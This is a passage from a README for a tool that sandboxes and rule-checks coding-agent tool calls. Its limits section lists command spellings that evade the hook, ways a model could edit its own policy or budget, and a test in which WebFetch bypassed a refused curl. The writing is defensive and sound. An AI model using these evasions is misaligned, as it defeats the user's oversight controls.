- Tested on macOS with a canary server and `claude mcp list` (Claude Code 2.1.296, 2026-10-14). Real `npx` or `uvx` servers and Linux are not verified yet.

## Platform support

| Platform | Enforcement | Verified how |
|---|---|---|
| macOS | Seatbelt via `/usr/bin/sandbox-exec` | Canary tests under the real sandbox, end-to-end run with Claude Code 2.1.296 on macOS 27, 2026-10-12 |
| Linux | bubblewrap (`bwrap`) | CI on Ubuntu 24.04 and 26.04, with [Ubuntu's restriction on user namespaces](#ubuntu-blocks-bubblewrap) on. Not yet run on a developer's machine. |
| Windows | none | Not built: since the session lifecycle and `safeio` (M5, 2026-10-13) the binary does not compile for Windows (`O_NOFOLLOW`, `flock`); releases are macOS and Linux only |

**Help test Linux.** If you use Linux on your own computer, this script installs the latest release in a throwaway home and checks setup, the sandbox, `doctor --prove`, `report` and uninstall. It takes a few seconds, needs bubblewrap and python3 but no sudo and no Claude Code, and does not touch your own settings or sessions:

```sh
curl -fsSLO https://raw.githubusercontent.com/Panda-Taps-LLC/watchdeck/main/scripts/linux-check.sh
sh linux-check.sh
```

Paste what it prints into [an issue](https://github.com/Panda-Taps-LLC/watchdeck/issues), whether it passes or fails. It sends nothing itself, and the result leaves out your user name, home and host name. On a desktop, `--clipboard` also tests `report --share --copy`; that replaces what is on your clipboard. It does not test notifications, the dashboard or a live Claude Code session.

Linux is weaker than macOS, and `run` prints a warning for each gap: `exec` allow-lists are not enforced; `network: localhost` is treated as `none` because an unprivileged network namespace has no usable loopback; deny patterns such as `**/.env` cannot be hidden, only literal paths can.

### Ubuntu blocks bubblewrap

Since 24.04, Ubuntu lets a program create a user namespace only when an AppArmor rule allows it. bubblewrap needs one, so without a rule it cannot start. `watchdeck setup` and `watchdeck doctor` then say so (since v0.6.1), and nothing is set up: watchdeck does not run a skill script outside the sandbox.

| Ubuntu | With `bubblewrap` installed |
|---|---|
| 22.04 | Works: this restriction is not there |
| 24.04 | Blocked: Ubuntu has a rule for bubblewrap, but only as an optional extra |
| 25.04 and later, 26.04 included | Works: the rule is installed and on |

On 24.04, take that one rule from Ubuntu's own package and load it. `watchdeck setup` prints these commands and never runs them:

```sh
cd "$(mktemp -d)" && apt download apparmor-profiles && dpkg-deb -x apparmor-profiles_*.deb .
sudo install -m 644 usr/share/apparmor/extra-profiles/bwrap-userns-restrict /etc/apparmor.d/
sudo apparmor_parser -r /etc/apparmor.d/bwrap-userns-restrict
```

Then run `watchdeck setup` again. The rule stays after a restart. It lets bubblewrap create the namespace and takes the extra privileges away from whatever bubblewrap starts, so other programs stay restricted. Installing the whole `apparmor-profiles` package would work too, but also loads rules for ping, dnsmasq, php-fpm, Samba and others. To undo it, run `sudo apparmor_parser -R /etc/apparmor.d/bwrap-userns-restrict` and delete that file.

**If you use Claude Code's own Bash sandbox** (`/sandbox`), that rule can stop it from starting, because it needs privileges inside bubblewrap that the rule removes ([reported on 26.04](https://github.com/anthropics/claude-code/issues/87680)). On 24.04, use [the rule in Claude Code's documentation](https://code.claude.com/docs/en/sandbox-troubleshooting#add-an-apparmor-profile-for-bubblewrap) instead, not as well: both are for the same program. It should work for watchdeck too, but that has not been tested, and it is wider: any program can then get a full user namespace by starting itself through bubblewrap.

**Avoid turning the restriction off** with `sysctl kernel.apparmor_restrict_unprivileged_userns=0`. That works, but for every program on the computer, and the restriction is there because user namespaces have been a common step in attacks on the Linux kernel.

In a container the restriction belongs to the host, so the rule has to be loaded there.

## What this does not do

Read this before relying on it.

- **Prose is not sandboxed.** A `SKILL.md` that talks the agent into misusing its own tools (reading a file with the Read tool, calling WebFetch) is outside the sandbox. The manifest's `tools` field is a declaration that `audit` compares against the prose; it is a flag, not a block.
- **Copy-then-run is only partly mitigated.** A skill whose instructions say "copy `scripts/x.py` to `/tmp` and run it there", or `cat scripts/x.py | python3`, produces a command that references no skill root. The hook attaches an instruction telling the agent not to do this, a command that feeds a skill script to an interpreter through stdin or a here-doc is asked rather than rewritten, and `audit` flags relocation instructions in the prose. A command that references no skill path at all gets no opinion. This cannot be made impossible; OS application sandboxes share the limit.
- **Command recognition is a parser, not a proof.** The hook recognises a skill script through interpreters, `./script`, `cd dir && …`, quoting, chains and pipes. A form it does not recognise gets no opinion.
- **An ambiguous command you approve runs unsandboxed.** When the hook cannot tell which skill script a command runs (pipes into an interpreter, `eval`, command substitution, here-docs), it asks without rewriting. If you say yes, the original command runs outside the sandbox. The prompt says so; the agent is told to run the script directly instead.
- **Network is binary.** `none | localhost | all`. Seatbelt filters by address and port, not hostname, so domain allow-lists need a local proxy, which is not built (see [Roadmap](#roadmap)).
- **The sandbox is the operating system's.** macOS Seatbelt via `sandbox-exec` (deprecated by Apple for years, still what Claude Code itself uses); bubblewrap on Linux. Profiles are kept minimal and tested on each macOS release; a new release can change behaviour.
- **Linux enforcement is CI-tested only** and has the three gaps listed under Platform support.
- **Some scripts need cache directories.** The default profile does not let a script write to `~/.cache`, `~/Library/Caches` or `~/.npm/_cacache`. Package managers inside a script fail until you grant `watchdeck allow <skill> --caches`.
- **Exec allow-lists break on version-manager shims.** A manifest's `exec` list names absolute paths. Where `python3` on PATH is a pyenv, asdf or mise shim, neither the shim nor the real interpreter is listed and the run fails with "bad interpreter" and exit 126. `exec: any` is the default for this reason. Since v0.4.0, `watchdeck allow <skill> --exec PATH` adds a program to the list from your side (the trailer names it); you name the real program yourself, and watchdeck does not work a shim's chain out for you. A program you add that is in, or leads into, a place the sandboxed script may write (the working directory, a temp dir, a write grant) is ignored with a warning, since the script could swap it.
- **No Windows.** The binary does not build for Windows today; releases are macOS and Linux only.
- **Rewriting the command changes its text.** A skill that pre-approved its script with `allowed-tools: Bash(…/scripts/x.sh *)` will prompt once per run after the rewrite until you opt it into `watchdeck allow <skill> --auto`.
- **Your Claude Code Bash deny and ask rules are checked before the rewrite, not after.** Claude Code matches its `permissions.deny` and `ask` rules against the rewritten `watchdeck run … -c '…'` text, where a rule such as `Bash(curl *)` cannot see the curl. So before rewriting, the hook matches your Bash rules from every settings file against the original command, with Claude Code's documented semantics: subcommands, wrappers, leading assignments, `*` and `:*`. A deny rule denies. An ask rule or an unparseable command asks and keeps the rewrite, so a command you approve there still runs sandboxed (`TestNativeRulesDenyBeforeRewrite`, `TestNativeRulesAskBeforeRewrite`, `TestNativeRulesUnparseableAsks`, `TestNativeRulesBareBashDeniesAll`, `TestMatchBashDocExamples`). The hook cannot do more than your rules do: `/usr/bin/curl …` and `sh -c 'curl …'` are not matched by `Bash(curl *)`, in Claude Code or here. Allow rules are never consulted, and parameter rules such as `Bash(run_in_background:true)` keep working because the rewrite keeps every other input field. A settings file that cannot be read makes every rewritten command ask. Details: [`DESIGN.md`](DESIGN.md), "Native rules before the rewrite".
- **Nested sandboxes fail closed.** If Claude Code's own Bash sandbox is on, `watchdeck run` must be listed in `sandbox.excludedCommands` (`watchdeck enforce install` does this). Without it the wrapper exits 126 with a message rather than running the script unconfined.
- **Expect prompts.** A Bash command the model types that runs a watchdeck command able to change a setting (`allow`, `rules add|remove|set|recommended|reconcile`, `inbox resolve`, `setup`, `uninstall`, `enforce`, `mcp`, `service`, `ui --stop` and so on) gets the hook's ask (since 2026-10-19). What a plain hook ask (one without a rewritten command) does under `bypassPermissions` and `dontAsk` has not been checked (see [Budgets](#budgets), "It is not a lock", and [`DESIGN.md`](DESIGN.md) section 21). Read-only commands such as `status`, `doctor`, `rules list` and a bare `rules budget` pass. A `watchdeck rules budget` command that would change the budget is refused, not asked, in a form the hook can read. Some readable spellings that would run nothing get only the ask, and so do some spellings with an expansion; the spellings below that hide a command from the hook hide a budget command too, so this is a speed bump, not a lock ([Budgets](#budgets)). A watchdeck command next to `xargs` or `parallel` at least asks too, read-only or not, and so does any command that names watchdeck and holds a `$`, a backtick or a backslash (`a=watchdeck; $a rules reconcile`, `printf 'watchdeck\tuninstall --yes' | sh`, or a read-only `watchdeck rules list > "$HOME/x"`). A command whose words are produced at run time by another program (`tr`, `sed`, `base64`, a `printf` escape) is not caught even when `watchdeck` appears in its text (`echo watchdeck_uninstall_--yes | tr _ ' ' | sh`), and neither is a name assembled from pieces (`x=watch; ${x}deck …`): the hook asks only about the text Claude Code hands it, and Claude Code's own permission flow for that Bash call is then the check (`TestModelTypedMutatingCommandsAsk`, `TestModelTypedReadOnlyCommandsPass`). Details: [`DESIGN.md`](DESIGN.md) section 10. Any Bash command whose arguments include a skill script path is rewritten and asked, including `cat` or `head` of a script file. `watchdeck allow <skill> --auto` lifts the prompt only for a plain interpreter call of the skill's script (an optional leading `cd`, then one call); `cat`, `head`, chains and pipes are asked every time.
- **The hook costs a few milliseconds per tool call it sees.** It runs on every Bash command. A settings install runs it on each of Read, Write, Edit, MultiEdit and NotebookEdit only when a rule needs that tool and Claude Code has no installed native rule that covers it (since 2026-10-19); with the default packs and the recommended rules installed, that leaves the four write tools. The plugin's `hooks.json` is static, so a plugin install always runs it on those file tools, and on WebFetch, WebSearch, Grep, Glob and MCP tools, whether or not a rule needs them; use `watchdeck setup` instead of the plugin's hooks to avoid that cost. With a spend budget set, a settings install runs the hook on every tool call, and the hook reads the session's transcript; on 2026-12-14 a call under a budget took about 6 to 8 ms median ([`DESIGN.md`](DESIGN.md) section 21). A session's first tool call, and calls past a warning point, may take about 0.1 s more while the hook waits for the message that made the call ([Budgets](#budgets), "It overshoots a little"). Measured with `scripts/measure-hook.sh` on 2026-12-31 on an M-series Mac (three runs, the machine in use): a no-opinion Bash call takes 5.3 to 7.3 ms median, 5.9 to 8.6 ms at p95, no slower than v0.6.0 at the median in the same runs ([`DESIGN.md`](DESIGN.md) section 33). Earlier that day, with the machine very busy: a no-opinion Bash call takes 5.6 to 6.9 ms median, 6.2 to 7.8 ms at p95, at most 0.09 ms slower than v0.5.1 at the median in the same runs ([`DESIGN.md`](DESIGN.md) section 31). On 2026-12-30: a no-opinion Bash call takes 5.6 to 6.9 ms median, 6.6 to 7.6 ms at p95, at most 0.15 ms slower than v0.5.0 in the same runs ([`DESIGN.md`](DESIGN.md) section 28). On 2026-12-28: a no-opinion Bash call takes 5.7 to 6.3 ms median, 6.4 to 7.1 ms at p95, within 0.36 ms of v0.4.0 in the same runs ([`DESIGN.md`](DESIGN.md) section 25). On 2026-12-21: a no-opinion Bash call takes 5.9 to 6.3 ms median, 6.8 to 7.6 ms at p95, within 0.31 ms of v0.3.0 in the same runs ([`DESIGN.md`](DESIGN.md) section 23); on 2026-12-17 it took 6.3 to 6.6 ms median, 7.3 to 8.0 ms at p95 (section 21); on 2026-12-04 it took 5.4 to 6.1 ms median, 5.9 to 7.0 ms at p95 on a quieter machine (section 19); on 2026-10-20 it took about 5.2 ms median, 5.3 to 6.7 ms at p95 (section 12); on 2026-10-14 it took about 4.9 ms and a Read about 4.6 ms; on 2026-10-12 the no-opinion Bash median was about 6.7 ms on a busier machine, up from about 4.7 ms before the dashboard was linked into the same binary. The owner chose one binary over a separate hook binary.
- **The dashboard trusts whoever holds its link.** `watchdeck ui` listens on 127.0.0.1 only, behind a token carried in the URL fragment. The token is kept in the state dir (`~/.local/state/watchdeck/ui.token`, mode 0600) so the dashboard can be reopened and restarted on the same link; sandboxed skill scripts cannot read that dir. Anyone who can read that link or file, or run code as your user, can use the dashboard, including granting. A sandboxed script with `network: localhost` can reach the port, but every API call needs the token. It is a local tool, not multi-user auth. Started from a terminal it exits after 30 idle minutes; started with `--ensure` or as a service it runs until `watchdeck ui --stop`.
- **The activity log records what the hook and the sandbox saw.** It is on by default at `${XDG_STATE_HOME:-~/.local/state}/watchdeck/activity.jsonl`, mode 0600, rotated at 8 MiB. Each record holds the shell command the hook judged, session and tool ids, the decision and its reason, the run's outcome and exit code, and the lines of the script's output that matched a denial pattern (at most 200 bytes each). The rest of a script's output is never stored. When the model invokes a skill through the Skill tool, its input is stored too, capped at 2 KiB; it can contain prompt text. Since 2026-10-14 a tool call a rule pack, a policy rule or a gate answered is recorded too, with the rule ids and, for a file or web gate, the path with home as `~` or the host; never file contents, and for such a Bash call only the program name, not the command. A command that touches no skill and hits no rule is not recorded, unless auto mode denies it; that denial keeps the program name only. A spend budget's warnings and stops are recorded too: the amounts, the cap and the tool's name, never the command or the prompt. `WATCHDECK_ACTIVITY=off` turns the log off.
- **Session lifecycle records say which sessions are open.** Since M5.2 the hook also runs on SessionStart, SessionEnd and UserPromptSubmit, for every session, skill or not. It appends a start, end or (at most once a minute) heartbeat record to `${XDG_STATE_HOME:-~/.local/state}/watchdeck/sessions.jsonl` (0600, rotated at 4 MiB) and keeps one marker file per open session in `live/` beside it. A record holds the session id, the transcript path, the working directory, the time, and the start source or end reason; the prompt text is never stored. The hook prints nothing for these events. It also runs when Claude Code asks for a permission or ends a turn, and keeps one small file per waiting session in `waiting/` beside them: the kind of wait, since when, the tool's name for a permission, the transcript path and the working directory; never the command, the question or a message. That file is deleted when the session goes on or ends. The hook never answers a permission prompt. `WATCHDECK_LIFECYCLE=off` turns all of it off.
- **The map reads your transcripts, locally.** Codex CLI's session logs under `~/.codex/sessions` (or `$CODEX_HOME`) are read the same way ([Codex CLI](#codex-cli)). The dashboard's agent map reads this machine's Claude Code transcripts under `~/.claude/projects` read-only, when it builds the session index and when you open a session; it keeps only that local index (mode 0600), shows only what you can already read in Claude Code, and is disabled with `watchdeck ui --no-transcripts`, which then shows watchdeck's own events only. Nothing is sent anywhere. With a spend budget set, the hook also reads token counts from transcripts (see [Budgets](#budgets)). The plugin's in-session band never opens a transcript; it reads only the activity log, through the binary.
- **"Declared versus did" is a floor.** The map shows what the hook rewrote and what the sandbox reported. A denial the script swallowed without printing, or a command the hook never saw, does not appear. Denial hints are matched from output text and are marked as heuristics.
- **Rules you add have limits (since 2026-10-19).** Details and tests are in [`DESIGN.md`](DESIGN.md), section 9, "Known limits".
  - The Read rules for SSH and AWS keys also match other accounts' homes; the recommended native rules cover only yours. Once Read is unhooked, reading another account's key file is no longer asked about.
  - A denial reason that quotes only part of a command keeps that part in the activity log.
  - `nice -n"$N" echo rm …` and `stdbuf -o"$M" echo rm …` are read as `rm` under a `Bash(rm *)` rule, so they are denied though they only echo.
  - `rules add` refuses native values with `(` or `)`, a `~` not followed by `/`, a `..` segment or a control character, a `--command` prefix with `*` and a `--domain` that is not a bare host. A trailing slash names a directory: `dir/` becomes `./dir/**`. Two hook rules with the same text share one id, so the second replaces the first. A change that touches both the settings file and the overrides file writes each file atomically, not both together.
  - A recommended rule you removed by hand stays removed: `setup`, `watchdeck rules recommended --install` and the dashboard's Add all first check for rules removed by hand and decline them (since 2026-10-19; `TestRecommendedInstallReconcilesFirst`, `TestRulesRecommendedInstallReconcilesFirst`). `--install --all`, or adding that one rule, brings it back. `setup --file PATH` moves only the hooks; the recommended rules always go to your user settings file. Uninstall's confirm shows how many rules it removes; `--dry-run` lists them. If you delete a rule watchdeck added and later type the same rule yourself, watchdeck still counts it as its own until its next write; `rules remove` or `uninstall` would take it. Run `watchdeck rules list` after a hand edit and remove the row first if you want to keep your copy. Settings that hold the older `Read(./.env)` spellings do not count as having the bare `Read(.env)` rules, so setup adds the bare ones beside them.
  - The settings lock does nothing on Windows. Linux managed settings paths are checked by table only. `rules list --json` shows a file's read error as `{}`; the message is in `warnings`.
  - The plugin's hooks file still registers every file tool.
- **The dashboard has limits too (since 2026-10-19).** Details are in [`DESIGN.md`](DESIGN.md), section 10, "Known limits".
  - Recent decisions on Home come from the activity log only. A call one of your Claude Code deny rules refused shows in the session's map, not in Recent.
  - An MCP server's page is read-only; wrap or unwrap it with `watchdeck advanced mcp`.
  - Only built-in watchdeck rules have an on/off switch; any other rule is removed, not switched off.
  - Undo of an added rule removes it only while watchdeck still owns the string; if you edited it by hand, undo stops and says so. Undo of a built-in rule's change clears every change you made to that rule.
  - Saving dashboard autostart rewrites `config.yaml` without its comments and without a backup.
  - Every browser check so far ran in Chromium; Safari is not verified.
- **Plan 08's features have limits (since 2026-10-24).** Details are in [`DESIGN.md`](DESIGN.md), section 14.
  - Leak watch finds secret-shaped strings after the fact. It blocks nothing, its patterns are lexical, and it does not scan what you typed.
  - A rule that covers every route does not cover skill scripts: their sandbox grant only widens. Its shell rules match text, not paths, and its Grep and Glob rule needs the hook registered for those tools.
  - The host's entry in `sandbox.network.deniedDomains` is designed, not tested against Claude Code.
  - A pause or a timed grant never allows what Claude Code's own rules, auto mode or a person refused; a paused rule has no opinion, and a timed grant still asks.
  - Rule counts come from the activity log's window, and a Claude Code Bash rule is counted only when watchdeck checked it before sandboxing a skill script.
- **A spend budget is an estimate, not a boundary.** Its figure is the tokens at API list prices; a subscription is billed differently. A session ends up over its cap by about one model call per running agent. A model with shell access can edit the policy file or the spend state, or run a budget command in a form the hook does not read. See [Budgets](#budgets).
- **Codex CLI gets part of it.** watchdeck's own rules apply there only after you install the hook and trust it in Codex, and the skill sandbox, budgets and your Claude Code rules do not apply at all ([Codex CLI](#codex-cli)). For [Copilot CLI and opencode](#copilot-cli-and-opencode) watchdeck shows a state and enforces nothing. Other coding agents are not covered.
- **What the models actually did when told no**, in 18 headless sessions on 2026-10-20 and 2026-10-21: [DENIED.md](DENIED.md). No marker leaked. Claude Code's own rules refused every Read of the secret and every `curl`, and the sandbox refused every skill-script connect it saw; no model routed around that, though the hook had also told each one not to. Three WebFetch calls went around a refused `curl` with nothing to stop them; they failed only on WebFetch's HTTPS upgrade. Two addenda of 2026-10-25 (UTC) add four sessions: with a rule for every route on the host, the hook refused each model's curl and no model tried WebFetch; and leak watch listed a fake token Haiku read and repeated, in the result and the reply.

## Codex CLI

Since 2027-01-02, unreleased. watchdeck shows your Codex CLI sessions beside your Claude Code ones, and can check what Codex does against watchdeck's own rules. The sessions need no setup: watchdeck reads the logs Codex writes under `~/.codex/sessions` (or `$CODEX_HOME/sessions`). The rules are off until you turn them on.

| | Claude Code | Codex CLI |
|---|---|---|
| Sessions list, search, and the map with subagents | yes | yes |
| Live, idle or ended | yes | yes |
| Tokens per session | yes | yes |
| Cost estimate | yes | no: watchdeck has no OpenAI prices |
| Secrets seen in a transcript ([Leak watch](#leak-watch)) | yes | yes, but no rule to add |
| Rule packs and your `overrides.yaml` rules | yes | **after you turn them on**, and "ask" blocks |
| Rules in your Claude Code settings, the recommended ones included | yes | **no** |
| The sandbox for skill scripts | yes | **no** |
| Spend budgets | yes | **no** |
| `watchdeck report` | yes | no |

### Turn the rules on

1. Run `watchdeck enforce install --codex`. It adds one hook to `~/.codex/hooks.json`, with a backup.
2. Start `codex`, type `/hooks`, and trust the watchdeck hook. **Until you do, Codex skips it and runs every call unchecked.** Codex asks again whenever the hook changes.
3. Use Codex once, then run `watchdeck doctor`. Its "codex hook" line says when Codex last ran the hook.

`watchdeck enforce uninstall --codex` removes it, and so does `watchdeck uninstall`.

### What the rules do there

- They check shell commands, file edits (`apply_patch`, each file of the patch) and MCP tools.
- **A rule that asks in Claude Code blocks in Codex.** A Codex hook cannot ask, and Codex runs the call if one tries. The reason says so. Run the command yourself, or change or [pause the rule](#allow-for-a-while).
- Codex reads files with shell commands, so a rule on the Read tool does nothing there. The rules on shell commands do, such as the built-in ones for private keys and credentials.
- It is not a boundary. Codex does not run hooks for web search or for text typed into a program that is already running, and a command can be written in a form no rule matches.
- Skill scripts run in Codex's own sandbox only. watchdeck's sandbox cannot start inside it (tried on Linux).

### What to know about the sessions

- On a Codex session's map, "Blocked" means another hook in Codex refused the call; "watchdeck" means a watchdeck rule did. A command that Codex's own sandbox stopped looks like any failed command.
- A session is open while Codex holds its lock file. After a crash the file stays until Codex next starts, so the session can look idle or live. Versions of Codex without lock files show live while the log is being written, and unknown otherwise.
- When a turn has finished, the session is in [Waiting on you](#sessions-waiting-on-you), usually within 15 seconds and for up to 12 hours.
- A session that waits for your approval looks live: Codex does not write permission prompts to its log.
- The count of live sessions in the sidebar and in `watchdeck status` is Claude Code only.
- Archived sessions (`archived_sessions/`) and compressed logs (`.jsonl.zst`) are not read.
- `--no-transcripts` turns the reading off. The rules do not need it.

Checked with Codex CLI 0.180.0 on Linux, with a scripted local model in place of OpenAI's. Not tested: a real account, macOS, logs of older versions (reading their token counts is designed from the source and tested on made-up rows).

## Copilot CLI and opencode

Since 2027-01-02, unreleased. The dashboard lists the sessions of GitHub Copilot CLI and opencode as working, waiting for you, or done. **That is all: no rule, sandbox, budget or secret check applies in them,** and they have no map, search or token count.

| | Setup | Waiting on you shows |
|---|---|---|
| Copilot CLI | none: watchdeck reads `~/.copilot/session-state` (or `$COPILOT_HOME`) | permissions, questions, plans, finished turns, errors |
| opencode | `watchdeck opencode install`, then restart opencode | permissions, questions, finished turns, errors |

opencode keeps a question on screen in memory only, so watchdeck adds a small plugin, `~/.config/opencode/plugins/watchdeck.js`. It writes each session's title, folder, model and state, and the name of the tool that asks, to watchdeck's state directory on this computer. It stores no prompt, reply or command and sends nothing anywhere. `watchdeck opencode uninstall` deletes it and its records, and so does `watchdeck uninstall`.

- opencode's first start with a plugin, any plugin, can hang for a minute: opencode then installs its own plugin packages from npm, once. It took 71 seconds on the test machine and 0.1 seconds the next time. watchdeck's plugin needs no package.
- A session is done when its program is no longer running. Sessions from before the plugin was installed are not listed.
- A wait older than 12 hours is no longer shown.
- With `--no-transcripts`, Copilot CLI sessions are not read and opencode sessions have no title.
- `watchdeck sessions` and `watchdeck status` do not include them.
- opencode also loads plugins from other folders, such as `$OPENCODE_CONFIG_DIR`; watchdeck writes only to the one above.

Checked on Linux with Copilot CLI 1.0.129 and opencode 1.19.6, each with a scripted local model. Not tested: real accounts, macOS, the opencode terminal screen (its server was used), and a real plan in Copilot CLI.

## Troubleshooting

Start with `watchdeck doctor` (`/watchdeck:status` runs it inside a session); it checks most of what follows. If your build does not have it yet, or it points at something below:

**Claude Code asks before `cat` or `head` of a skill's script.** Any Bash command that names a skill script is rewritten and asked, even for an auto-allowed skill. Let the agent read scripts with the Read tool instead.

**A run exits 126 with "could not apply the sandbox (nested sandbox)".** Claude Code's own Bash sandbox is on and `watchdeck run *` is not in `sandbox.excludedCommands`. `watchdeck enforce status` shows it; `watchdeck enforce install` (or Install on the Enforce page) adds it. With the plugin, add the entry to your settings yourself.

**On Ubuntu, setup says that the AppArmor restriction stops bubblewrap.** See [Ubuntu blocks bubblewrap](#ubuntu-blocks-bubblewrap).

**A run exits 126 with "bad interpreter".** The skill's manifest has an `exec` allow-list and `python3` on your PATH is a pyenv, asdf or mise shim, or a venv's. The trailer names the manifest's list. Add the real program with `watchdeck allow <skill> --exec PATH`. A pyenv or asdf shim is a shell script that runs the tool's own helpers and coreutils, so list the real interpreter (`pyenv which python3`, `asdf which python3`) and have the command call it by that path; allowing the shim itself means listing everything it runs. A mise shim is a link to `mise` itself, so list `mise which python3` the same way. Inside an active venv, `command -v python3` prints the venv's link in the project, which `run` ignores (the script could repoint it): list `realpath "$(command -v python3)"`. A framework build of Python, such as Homebrew's, is a launcher that then starts `Resources/Python.app/Contents/MacOS/Python` under the same `Versions/3.X` directory, so list that too; without it the run fails with a `posix_spawn` error rather than "bad interpreter". `allow --exec` warns when the path is under the current directory (unless that is your home, `/`, or on macOS a directory above your home, where no run starts) or a temp dir. Or edit the manifest's list, or remove it to fall back to `exec: any`. `--exec` is in v0.4.0 and later; details in [MANIFEST](MANIFEST.md#watchdeck-allow).

**A skill's `allowed-tools` no longer pre-approves its script.** The rewrite changes the command text, so the pattern no longer matches. `watchdeck allow <skill> --auto` restores prompt-free runs for that skill.

**Typing a letter on the band does nothing.** Band keys are digits, from an empty prompt: `1` grant, `2` open the dashboard, `3` fix. While a denial is pending, a digit typed as the first character of a prompt presses the band key. (From the mod API's documented key rules and the plugin's tests; not yet checked in an interactive session.)

**The status line says "watchdeck is inactive".** With "did not run", the program at the path it names is there but failed: run `watchdeck version` in a terminal to see why, or install it again. With "program not found", the plugin needs the `watchdeck` program: install it, run `watchdeck setup` and start a new session ([Install](#install-set-up-uninstall)). The plugin looks for `watchdeck` on PATH, then in `~/.local/share/watchdeck/bin`, `/opt/homebrew/bin` and `/usr/local/bin`. Without it the hooks do nothing and Bash is never blocked.

**Where is the activity log?** `watchdeck paths` prints it, with every other location. `watchdeck activity` shows the newest records; `--summary` counts them.

**The dashboard says "Open the link printed by watchdeck ui".** The token lives in the tab that opened the link. A new tab, or a restarted server, needs the new link that `watchdeck ui` prints.

**`audit` exits 0 although a manifest is invalid.** That is the default, so the table always prints. Use `audit --strict` in scripts and CI.

**On Linux, `network: localhost` behaves like `none` and `exec` lists are ignored.** These are the known bubblewrap gaps under Platform support; `run` warns about each one.

## Against Claude Code's own controls

| Control | What it does | What it leaves open |
|---|---|---|
| `allowed-tools` in `SKILL.md` | Pre-approves listed tools for the invoking turn | Widens, never narrows. Every tool stays callable. |
| `disallowed-tools` (Claude Code) | Removes whole tools while a skill is active | Tool-granular only. Cannot say "Bash yes, but no network and only these paths". |
| Claude Code's Bash sandbox | Seatbelt or bubblewrap around all Bash commands, session-wide | Must be permissive enough for your own work, so a skill script can exfiltrate through any host you allowed. A PDF skill should have no network at all. |
| Hash lockfiles | Detect that a skill changed | Not how. "Hash differs" versus "now reads `~/.aws` and posts to a new domain" (`watchdeck diff` says how, [When a skill changes](#when-a-skill-changes)). |
| Static scanners | Pattern or LLM review of skill text at install time | Bypassed by payload-less skills, dormant behaviour and obfuscation. |
| watchdeck | Per-skill OS sandbox on script execution, manifest as a request, your grant as the ceiling | Prose, copy-then-run, hostname filtering (see above). |

## Roadmap

- **v0.1.0 (2026-11-04):** manifest, `audit`, hook, `run`, `allow`, `enforce`; macOS verified, Linux CI-tested; the dashboard (Home, Sessions with the agent map, Rules, Settings), activity log, `watchdeck rules` and the inbox, `watchdeck status`; the Claude Code plugin with its `open` and `status` commands and the in-session band.
- **v0.2.0 (2026-12-04):** tokens and an estimated cost per session; desktop notifications for new inbox items.
- **v0.3.0 (2026-12-17):** spend budgets, per session and per day ([Budgets](#budgets)).
- **v0.4.0 (2026-12-21):** `allow --exec`, like items grouped in Needs you, and `watchdeck diff` ([When a skill changes](#when-a-skill-changes)).
- **v0.5.0 (2026-12-28):** `watchdeck report` ([The report](#the-report)) and list prices for Claude Opus 5.6 and Sonnet 5.6.
- **v0.5.1 (2026-12-30):** `watchdeck report --share --copy`, a report that ends with what to do next, and a plugin that says how to install the missing program.
- **v0.6.0 (2026-12-31):** the dashboard shows what changed in a skill since you accepted it ([When a skill changes](#when-a-skill-changes)), and a script to check watchdeck on a real Linux machine.
- **v0.6.1 (2026-12-31):** `setup` and `doctor` say when Ubuntu stops bubblewrap, and `setup` prints the commands that fix it ([Ubuntu blocks bubblewrap](#ubuntu-blocks-bubblewrap)).
- **Later:** a notification when a skill changes, proxy-based domain allow-lists, `localhost` on Linux, manifests contributed for the most-installed public skills, session-state heuristics for copy-then-run; `infer` (Python AST, JS/TS, shell) and a declared-versus-actual report per skill.

## Development

`go vet ./... && go test ./...` must pass before a commit; macOS enforcement tests need `/usr/bin/sandbox-exec`, Linux tests need `bubblewrap`. `scripts/e2e.sh` runs one canary through a real `claude -p` session with a temporary settings file, `scripts/dogfood.sh` sets up an interactive session the same way, and `scripts/fixture-home.sh` builds the throwaway home the screenshots come from (its `--env FILE` writes the environment only when the build succeeded, and `scripts/fixture-env-check.sh` refuses to go on unless that environment points inside the fixture). None of them touch `~/.claude/settings.json`. `spikes/seatbelt/` holds the macOS experiments the design rests on. The rules for contributors are in [`CONTRIBUTING.md`](../CONTRIBUTING.md); security reports go through [`SECURITY.md`](../SECURITY.md).
